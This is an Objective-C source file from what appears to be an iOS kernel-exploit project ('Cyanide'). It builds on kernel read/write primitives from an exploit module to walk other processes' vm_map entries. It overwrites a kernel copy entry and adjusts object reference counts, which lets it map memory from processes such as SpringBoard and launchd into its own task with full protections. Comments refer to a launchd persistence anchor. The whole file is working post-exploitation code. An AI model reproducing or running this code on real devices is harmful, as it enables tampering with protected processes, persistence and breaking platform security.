//
//  vm.m
//  Cyanide
//
//  Created by seo on 3/29/26.
//

#import <Foundation/Foundation.h>
#import <time.h>
#import "RemoteCall.h"
#import "vm.h"
#import "../kexploit/krw.h"
#import "../kexploit/offsets.h"
#import "../kexploit/kutils.h"
#import "../kexploit/kexploit_opa334.h"
#import "../kexploit/terminus_bridge.h"

#define VM_PAGE_PACKED_PTR_BITS                         31
#define VM_PAGE_PACKED_PTR_SHIFT                        6
#define VM_KERNEL_POINTER_SIGNIFICANT_BITS              38
#define PAGE_MASK_K         (PAGE_SIZE - 1ULL)

extern kern_return_t mach_vm_allocate(task_t task, mach_vm_address_t *addr, mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(task_t task, mach_vm_address_t addr, mach_vm_size_t size);
extern kern_return_t mach_vm_map(vm_map_t target_task, mach_vm_address_t *address, mach_vm_size_t size, mach_vm_offset_t mask, int flags, mem_entry_name_port_t object, memory_object_offset_t offset, boolean_t copy, vm_prot_t cur_protection, vm_prot_t max_protection, vm_inherit_t inheritance);

// iOS 27 vm_map / vm_map_entry layout (ios-offsets-db 24B5089g + lara-f2
// REMOTECALL.md 27.0): the 26.0 table's off_vm_map_hdr=0x10 and
// off_vm_map_header_links_next=0x8 are stale AND TERM_OFF() ignores the
// profile's legitimate 0x0 values, so on 27 the header walk read vm_map+0x18
// (returning 0x8000000000) and every remote_read failed. Layout:
//   vm_map:     header @0x0 (first entry pointer @0x0), nentries @0x28
//   vm_map_entry (0x40): next @0x08, start @0x10, end @0x18,
//                tagged object pointer @0x28 (low 2 bits: 0=object,
//                1=kernel_object_default, 3=submap), alias|offset @0x30
//                (alias low 12 bits, byte offset high 52), flags @0x38.
#define VM27_MAP_HEADER          0x0ULL
#define VM27_MAP_NENTRIES        0x28ULL
#define VM27_ENTRY_NEXT          0x8ULL
#define VM27_ENTRY_START         0x10ULL
#define VM27_ENTRY_END           0x18ULL
#define VM27_ENTRY_OBJECT        0x28ULL
#define VM27_ENTRY_OFFSET        0x30ULL
#define VM27_ENTRY_FLAGS         0x38ULL
#define VM27_ENTRY_SIZE          0x40ULL

static bool vm_ios27_layout(void)
{
    return terminus_is_supported_ios27();
}

// Decode a 27-style tagged object pointer. Returns the vm_object (0 for
// null/sentinel/submap, which the caller treats as unmappable for this path).
static uint64_t vm27_decode_object(uint64_t raw, bool *isSubmap, bool *isNull)
{
    if (isSubmap) *isSubmap = false;
    if (isNull) *isNull = false;
    if (raw == 0) { if (isNull) *isNull = true; return 0; }
    if (raw == 1) return 0;              // kernel_object_default sentinel
    if ((raw & 3ULL) == 3ULL) { if (isSubmap) *isSubmap = true; return 0; }
    if ((raw & 3ULL) != 0) return 0;     // unknown tag
    return raw & ~3ULL;
}

// iOS 27 range cache (hot path): vm_map_find_entry walks the whole entry list
// from the head on every call, and each entry read is several 8-byte socket
// reads. A single battery/plist remote_read maps multiple pages of the same
// object and used to re-walk the entire SpringBoard vm_map per page (4010
// kreads / 19 s). Cache the last few entry ranges per map; a hit inside
// [start,end) needs no walk (validate the range again only if older than
// 200 ms). Keyed by map pointer, invalidated on mismatch.
#define VM27_RANGE_CACHE 16
typedef struct {
    uint64_t map, start, end, entry;
    uint64_t object, objectOffs;
    uint64_t stampNs;
    bool valid;
} Vm27RangeCacheEntry;
static Vm27RangeCacheEntry g_vm27RangeCache[VM27_RANGE_CACHE];
static int g_vm27RangeCacheNext = 0;

static bool vm27_range_cache_lookup(uint64_t map, uint64_t address,
                                    struct VMObject *out)
{
    uint64_t now = clock_gettime_nsec_np(CLOCK_MONOTONIC_RAW);
    for (int i = 0; i < VM27_RANGE_CACHE; i++) {
        Vm27RangeCacheEntry *e = &g_vm27RangeCache[i];
        if (!e->valid || e->map != map ||
            address < e->start || address >= e->end) continue;
        if (now - e->stampNs > 200000000ULL) {
            uint64_t rng[2] = {0, 0};
            kreadbuf(e->entry + VM27_ENTRY_START, rng, sizeof(rng));
            if (rng[0] != e->start || rng[1] != e->end) {
                e->valid = false;
                continue;
            }
            e->stampNs = now;
        }
        if (out) {
            out->vmAddress = address;
            out->address = e->object;
            out->objectOffset = e->objectOffs;
            out->entryOffset = address - e->start + e->objectOffs;
        }
        return true;
    }
    return false;
}

static void vm27_range_cache_insert(uint64_t map, uint64_t start, uint64_t end,
                                    uint64_t entry, uint64_t object,
                                    uint64_t objectOffs)
{
    Vm27RangeCacheEntry *e =
        &g_vm27RangeCache[g_vm27RangeCacheNext++ % VM27_RANGE_CACHE];
    e->map = map;
    e->start = start;
    e->end = end;
    e->entry = entry;
    e->object = object;
    e->objectOffs = objectOffs;
    e->stampNs = clock_gettime_nsec_np(CLOCK_MONOTONIC_RAW);
    e->valid = true;
}

uint64_t vm_map_get_header(uint64_t vm_map_ptr)
{
    if (vm_ios27_layout()) return vm_map_ptr + VM27_MAP_HEADER;
    return vm_map_ptr + off_vm_map_hdr;
}

uint64_t vm_map_header_get_first_entry(uint64_t vm_header_ptr)
{
    if (vm_ios27_layout()) return kread_ptr(vm_header_ptr + VM27_MAP_HEADER);
    return kread_ptr(vm_header_ptr + off_vm_map_header_links_next);
}

uint64_t vm_map_entry_get_next_entry(uint64_t vm_entry_ptr)
{
    uint64_t off = vm_ios27_layout() ? VM27_ENTRY_NEXT : off_vm_map_entry_links_next;
    return kread_ptr(vm_entry_ptr + off);
}

uint32_t vm_header_get_nentries(uint64_t vm_header_ptr)
{
    if (vm_ios27_layout()) return kread32(vm_header_ptr + VM27_MAP_NENTRIES);
    return kread32(vm_header_ptr + off_vm_map_header_nentries);
}

void vm_entry_get_range(uint64_t vm_entry_ptr, uint64_t *start_address_out, uint64_t *end_address_out)
{
    uint64_t range[2];
    kreadbuf(vm_entry_ptr + 0x10, &range[0], sizeof(range));
    if (start_address_out) *start_address_out = range[0];
    if (end_address_out) *end_address_out = range[1];
}

void vm_map_iterate_entries(uint64_t vm_map_ptr, void (^itBlock)(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop))
{
    uint64_t header = vm_map_get_header(vm_map_ptr);
    uint64_t entry = vm_map_header_get_first_entry(header);
    uint64_t numEntries = vm_header_get_nentries(header);

    while (entry != 0 && numEntries > 0) {
        uint64_t start = 0, end = 0;
        vm_entry_get_range(entry, &start, &end);

        BOOL stop = NO;
        itBlock(start, end, entry, &stop);
        if (stop) break;

        entry = vm_map_entry_get_next_entry(entry);
        numEntries--;
    }
}

uint64_t vm_map_find_entry(uint64_t vm_map_ptr, uint64_t address)
{
    __block uint64_t found_entry = 0;
    vm_map_iterate_entries(vm_map_ptr, ^(uint64_t start, uint64_t end, uint64_t entry, BOOL *stop) {
        if (address >= start && address < end) {
            found_entry = entry;
            *stop = YES;
        }
    });
    return found_entry;
}

bool VM_PACKING_IS_BASE_RELATIVE(struct VmPackingParams *p)
{
    return (p->vmpp_bits + p->vmpp_shift) <= VM_KERNEL_POINTER_SIGNIFICANT_BITS;
}

uint64_t vm_unpack_pointer(uint64_t packed, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        int64_t addr = (int64_t)packed;
        addr <<= (64 - params->vmpp_bits);
        addr >>= (64 - params->vmpp_bits - params->vmpp_shift);
        return (uint64_t)addr;
    }
    if (packed)
    {
        return (packed << params->vmpp_shift) + params->vmpp_base;
    }
    return 0;
}

uint64_t vm_pack_pointer(uint64_t ptr, struct VmPackingParams *params)
{
    if (!params->vmpp_base_relative)
    {
        return ptr >> params->vmpp_shift;
    }
    if (ptr)
    {
        return (ptr - params->vmpp_base) >> params->vmpp_shift;
    }
    return 0;
}

uint64_t VME_OFFSET(uint64_t vme_offset_raw)
{
    return vme_offset_raw << 12;
}

struct VMObject vm_get_object(uint64_t map, uint64_t address)
{
    struct VMObject result = {0};
 
    if (vm_ios27_layout() && vm27_range_cache_lookup(map, address, &result))
        return result;

    uint64_t entryAddr = vm_map_find_entry(map, address);
    if (!entryAddr) {
        printf("[%s:%d] vm_map_find_entry failed\n", __FUNCTION__, __LINE__);
        return result;
    }

    if (vm_ios27_layout()) {
        uint64_t start = 0, end = 0, objRaw = 0, offWord = 0;
        kreadbuf(entryAddr + VM27_ENTRY_START, &start, sizeof(start));
        kreadbuf(entryAddr + VM27_ENTRY_END, &end, sizeof(end));
        kreadbuf(entryAddr + VM27_ENTRY_OBJECT, &objRaw, sizeof(objRaw));
        kreadbuf(entryAddr + VM27_ENTRY_OFFSET, &offWord, sizeof(offWord));
        bool isSub = false, isNull = false;
        uint64_t obj = vm27_decode_object(objRaw, &isSub, &isNull);
        if (!obj || !is_kaddr_valid(obj)) {
            printf("[%s:%d] 27 object invalid raw=%#llx submap=%d null=%d for 0x%llx\n",
                   __FUNCTION__, __LINE__, (unsigned long long)objRaw,
                   isSub ? 1 : 0, isNull ? 1 : 0, (unsigned long long)address);
            return result;
        }
        uint64_t objectOffs = offWord & ~0xfffULL;
        if (end > start)
            vm27_range_cache_insert(map, start, end, entryAddr, obj, objectOffs);
        result.vmAddress = address;
        result.address = obj;
        result.objectOffset = objectOffs;
        result.entryOffset = address - start + objectOffs;
        return result;
    }
 
    struct vm_map_entry entry = {0};
    kreadbuf(entryAddr, &entry, sizeof(struct vm_map_entry));
 
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
 
    uint32_t vme_object = entry.vme_object_or_delta;
    uint64_t vmeObject = vm_unpack_pointer((uint64_t)vme_object, &params);
    if (!is_kaddr_valid(vmeObject)) {
        printf("[%s:%d] invalid VM object 0x%llx for user address 0x%llx\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)vmeObject,
               (unsigned long long)address);
        return result;
    }
 
    uint64_t vme_offset_raw = entry.vme_offset;
    uint64_t objectOffs = VME_OFFSET(vme_offset_raw);
 
    uint64_t entryOffs = address - entry.links.start + objectOffs;
 
    result.vmAddress    = address;
    result.address      = vmeObject;
    result.objectOffset = objectOffs;
    result.entryOffset  = entryOffs;
 
    return result;
}
 

static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject);

struct VMShmem vm_create_shmem_with_object(struct VMObject *object)
{
    return vm_create_shmem_with_object_len(object, PAGE_SIZE, true);
}

// As above, for `len` bytes (a page multiple) instead of one page.
// capToObject: keep the mapping inside the size the object reports. Off only
// for a caller that knows the range is valid from elsewhere: a vnode object
// can report far less than its file (SFUI.ttf: 16 KB for 8.3 MB) while every
// page of it faults in fine through the file's own mapping.
static struct VMShmem vm_create_shmem_with_object_len(struct VMObject *object, uint64_t len, bool capToObject)
{
    struct VMShmem shmem = {0};
    if (!object || !is_kaddr_valid(object->address)) {
        printf("[%s:%d] invalid VM object 0x%llx\n",
               __FUNCTION__, __LINE__,
               object ? (unsigned long long)object->address : 0);
        return shmem;
    }
    
    uint64_t objectSize = mach_vm_round_page(
        kread64(object->address + off_vm_object_vo_un1_vou_size));

    // The local region is scaffolding, not a copy. All that is ever mapped is a
    // single page, at object->entryOffset (see the mach_vm_map below) -- the
    // allocation only has to be long enough for the named entry's range to
    // contain that page. Sizing it to the whole remote object made mapping a
    // page of the dyld shared cache ask for an 8 GB local allocation, which
    // cannot be satisfied; that is why the launchd persistence anchor failed
    // every time on iOS 17 while SpringBoard, whose objects are small, worked.
    uint64_t roundedSize = mach_vm_round_page(object->entryOffset + len);
    if (capToObject && objectSize && roundedSize > objectSize) roundedSize = objectSize;
 
    mach_vm_address_t localAddr = 0;
    kern_return_t ret = mach_vm_allocate(mach_task_self_, &localAddr, roundedSize, VM_FLAGS_ANYWHERE);
    if (ret != KERN_SUCCESS) {
        // Should now be rare: the allocation is sized to the mapped page, not
        // the whole object. Keep the detail in case it ever fails again.
        printf("[%s:%d] mach_vm_allocate failed: %s (vmAddr=%#llx object=%#llx "
               "alloc=%#llx (object=%#llx) objectOffset=%#llx entryOffset=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret),
               (unsigned long long)object->vmAddress,
               (unsigned long long)object->address,
               (unsigned long long)roundedSize,
               (unsigned long long)objectSize,
               (unsigned long long)object->objectOffset,
               (unsigned long long)object->entryOffset);
        return shmem;
    }
 
    mach_port_t memoryObject = MACH_PORT_NULL;
    memory_object_size_t entrySize = roundedSize;
    ret = mach_make_memory_entry_64(mach_task_self_, &entrySize, (memory_object_offset_t)localAddr, VM_PROT_READ | VM_PROT_WRITE, &memoryObject, MACH_PORT_NULL);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_make_memory_entry_64 failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    // Each hop below feeds the next read and, ultimately, the ref_count bump
    // and the zone-element write at nextAddr. A failed read zero-fills, so an
    // unchecked chain would end in a write through a garbage pointer. Validate
    // every hop and back out (releasing the entry and the scaffolding) instead.
    uint64_t shmemNamedEntry = task_get_ipc_port_kobject(task_self(), memoryObject);
    if (!is_kaddr_valid(shmemNamedEntry)) {
        printf("[%s:%d] invalid named entry %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemNamedEntry);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    uint64_t shmemVMCopyAddr = kread64(shmemNamedEntry + off_vm_named_entry_backing_copy);
    if (!is_kaddr_valid(shmemVMCopyAddr)) {
        printf("[%s:%d] invalid backing copy %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)shmemVMCopyAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    // shmemVMCopyAddr is a vm_map_copy (named_entry.backing.copy), NOT a
    // vm_named_entry. iOS 27 vm_map_copy: first @0x00, last @0x08, offset
    // @0x10, size @0x20, nentries @0x28 — the profile key
    // vm_map_copy_first_entry is 0x0. Reading off_vm_named_entry_size (0x20)
    // returned the copy's SIZE (0xfc000 / 0x84000) as an entry pointer.
    // Legacy layouts keep the old offset (the field happened to be at 0x20).
    uint64_t copyFirstEntryOff = vm_ios27_layout()
        ? (uint64_t)off_vm_map_copy_first_entry
        : (off_vm_map_copy_first_entry ? (uint64_t)off_vm_map_copy_first_entry
                                       : (uint64_t)off_vm_named_entry_size);
    uint64_t nextAddr        = kread64(shmemVMCopyAddr + copyFirstEntryOff);
    if (!is_kaddr_valid(nextAddr)) {
        printf("[%s:%d] invalid copy entry %#llx\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    struct vm_map_entry entry = {0};
    uint64_t entry27[VM27_ENTRY_SIZE / 8] = {0};
    bool ios27 = vm_ios27_layout();
    // A failed read zero-fills, and zeros pass the submap/kernel-object check
    // below -- then the patched copy would be written back over the real
    // entry. Bail out unless every read of the entry succeeded.
    uint64_t errorsBefore = krw_op_error_count();
    if (ios27) kreadbuf(nextAddr, entry27, VM27_ENTRY_SIZE);
    else kreadbuf(nextAddr, &entry, sizeof(struct vm_map_entry));
    if (krw_op_error_count() != errorsBefore) {
        printf("[%s:%d] copy entry read failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }

    if (ios27) {
        bool isSub = false, isNull = false;
        uint64_t obj = vm27_decode_object(entry27[VM27_ENTRY_OBJECT / 8], &isSub, &isNull);
        if (!obj || isSub || isNull) {
            printf("[%s:%d] Entry cannot be a submap or kernel object\n", __FUNCTION__, __LINE__);
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }
    } else if (entry.vme_kernel_object || entry.is_sub_map) {
        printf("[%s:%d] Entry cannot be a submap or kernel object\n", __FUNCTION__, __LINE__);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
 
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
    uint64_t packedPointer = vm_pack_pointer(object->address, &params);
 
    // Account for the extra reference the patched copy entry below is about to
    // hold on this object. The kernel keeps its page accounting in the same
    // 32-byte write window, so bump the count only while it is holding still --
    // see kadjust32_stable(). If it will not settle, back out instead of
    // guessing: a ref_count left too low frees the object out from under
    // whoever else has it mapped.
    if (!kadjust32_stable(object->address + off_vm_object_ref_count,
                          +1, NULL, NULL)) {
        printf("[%s:%d] refusing to map: ref_count at %#llx would not settle\n",
               __FUNCTION__, __LINE__,
               (unsigned long long)(object->address + off_vm_object_ref_count));
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    
    if (ios27) {
        // Tagged direct-object pointer (tag 0) + alias|byte-offset. The entry
        // is 0x40 bytes; never write the old 0x58-byte struct over it.
        entry27[VM27_ENTRY_OBJECT / 8] = object->address;
        uint64_t alias = entry27[VM27_ENTRY_OFFSET / 8] & 0xfffULL;
        entry27[VM27_ENTRY_OFFSET / 8] = alias | (object->objectOffset & ~0xfffULL);
        if (!kwrite_zone_element(nextAddr, entry27, VM27_ENTRY_SIZE)) {
            printf("[%s:%d] copy entry write failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
                   (unsigned long long)nextAddr);
            mach_port_deallocate(mach_task_self_, memoryObject);
            mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
            return shmem;
        }
    } else {
    entry.vme_object_or_delta = (uint32_t)packedPointer;
    entry.vme_offset = object->objectOffset;

    if (!kwrite_zone_element(nextAddr, &entry, sizeof(struct vm_map_entry))) {
        // Don't map it. The reference taken above is deliberately KEPT: the
        // entry may already point at the object (partial write), and dropping
        // the reference could free the object under it. A leaked reference
        // is harmless; a missing one is a use-after-free.
        printf("[%s:%d] copy entry write failed at %#llx — not mapping\n", __FUNCTION__, __LINE__,
               (unsigned long long)nextAddr);
        mach_port_deallocate(mach_task_self_, memoryObject);
        mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
        return shmem;
    }
    }
 
    mach_vm_address_t mappedAddr = 0;
    vm_prot_t curProt = VM_PROT_ALL | VM_PROT_IS_MASK;
    vm_prot_t maxProt = VM_PROT_ALL | VM_PROT_IS_MASK;
 
    ret = mach_vm_map(mach_task_self_, &mappedAddr, len, 0,
                       VM_FLAGS_ANYWHERE, memoryObject,
                       (memory_object_offset_t)object->entryOffset,
                       FALSE, curProt, maxProt, VM_INHERIT_NONE);
    if (ret != KERN_SUCCESS) {
        printf("[%s:%d] mach_vm_map failed: %s (len=%#llx entryOffset=%#llx entry=%#llx object size=%#llx)\n",
               __FUNCTION__, __LINE__, mach_error_string(ret), (unsigned long long)len,
               (unsigned long long)object->entryOffset, (unsigned long long)roundedSize, (unsigned long long)objectSize);
        mappedAddr = 0;
    }
 
    ret = mach_vm_deallocate(mach_task_self_, localAddr, roundedSize);
    if (ret != KERN_SUCCESS)
        printf("[%s:%d] mach_vm_deallocate failed: %s\n", __FUNCTION__, __LINE__, mach_error_string(ret));
 
    shmem.port          = (uint64_t)memoryObject;
    shmem.remoteAddress = object->vmAddress;
    shmem.localAddress  = (uint64_t)mappedAddr;
    shmem.used          = (mappedAddr != 0);
 
    return shmem;
}

struct VMShmem vm_map_remote_page(uint64_t vmMap, uint64_t address)
{
    struct VMShmem shmem = {0};
    struct VMObject vmObject = vm_get_object(vmMap, address);
    if (!vmObject.address)
    {
        printf("[%s:%d] Failed to get VM object for 0x%llx\n", __FUNCTION__, __LINE__, (unsigned long long)address);
        return shmem;
    }
 
    return vm_create_shmem_with_object(&vmObject);
}

// Entry facts for walking another task's map without re-searching it per
// page (vm_map_remote_page looks the address up from the first entry every
// time). NO when the entry can't be read.
bool vm_map_entry_info(uint64_t entryAddr, struct VMEntryInfo *out)
{
    if (!out || !is_kaddr_valid(entryAddr)) return false;
    if (vm_ios27_layout()) {
        uint64_t start = 0, end = 0, objRaw = 0, offWord = 0, flags = 0;
        uint64_t errorsBefore = krw_op_error_count();
        kreadbuf(entryAddr + VM27_ENTRY_START, &start, sizeof(start));
        kreadbuf(entryAddr + VM27_ENTRY_END, &end, sizeof(end));
        kreadbuf(entryAddr + VM27_ENTRY_OBJECT, &objRaw, sizeof(objRaw));
        kreadbuf(entryAddr + VM27_ENTRY_OFFSET, &offWord, sizeof(offWord));
        kreadbuf(entryAddr + VM27_ENTRY_FLAGS, &flags, sizeof(flags));
        if (krw_op_error_count() != errorsBefore) return false;
        bool isSub = false;
        uint64_t obj = vm27_decode_object(objRaw, &isSub, NULL);
        out->start = start;
        out->end = end;
        out->isSubmap = isSub;
        out->protection = (uint32_t)((flags >> 7) & 0x7ULL);
        out->offset = offWord & ~0xfffULL;
        out->object = obj;
        if (out->object && !is_kaddr_valid(out->object)) out->object = 0;
        return true;
    }
    struct vm_map_entry entry = {0};
    uint64_t errorsBefore = krw_op_error_count();
    kreadbuf(entryAddr, &entry, sizeof(entry));
    if (krw_op_error_count() != errorsBefore) return false;
    struct VmPackingParams params = {0};
    params.vmpp_base  = VM_MIN_KERNEL_ADDRESS;
    params.vmpp_bits  = VM_PAGE_PACKED_PTR_BITS;
    params.vmpp_shift = VM_PAGE_PACKED_PTR_SHIFT;
    params.vmpp_base_relative = VM_PACKING_IS_BASE_RELATIVE(&params) ? 1 : 0;
    out->start = entry.links.start;
    out->end = entry.links.end;
    out->isSubmap = entry.is_sub_map;
    out->protection = (uint32_t)entry.protection;
    out->offset = VME_OFFSET(entry.vme_offset);
    out->object = entry.is_sub_map ? 0 : vm_unpack_pointer((uint64_t)entry.vme_object_or_delta, &params);
    if (out->object && !is_kaddr_valid(out->object)) out->object = 0;
    return true;
}

struct VMShmem vm_map_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    // Absolute object offset with a zero entry offset: the copy entry is
    // patched with vme_offset = objectOffset (0 here), so the mapping offset
    // alone selects the bytes.
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, true);
}

struct VMShmem vm_map_file_object_range(uint64_t object, uint64_t objectOffset, uint64_t len)
{
    struct VMObject o = { .vmAddress = 0, .address = object, .objectOffset = 0, .entryOffset = objectOffset };
    return vm_create_shmem_with_object_len(&o, len, false);
}

void vm_shmem_release(struct VMShmem *shmem, uint64_t len)
{
    if (!shmem) return;
    if (shmem->localAddress) mach_vm_deallocate(mach_task_self_, (mach_vm_address_t)shmem->localAddress, len);
    if (shmem->port) mach_port_deallocate(mach_task_self_, (mach_port_name_t)shmem->port);
    memset(shmem, 0, sizeof(*shmem));
}

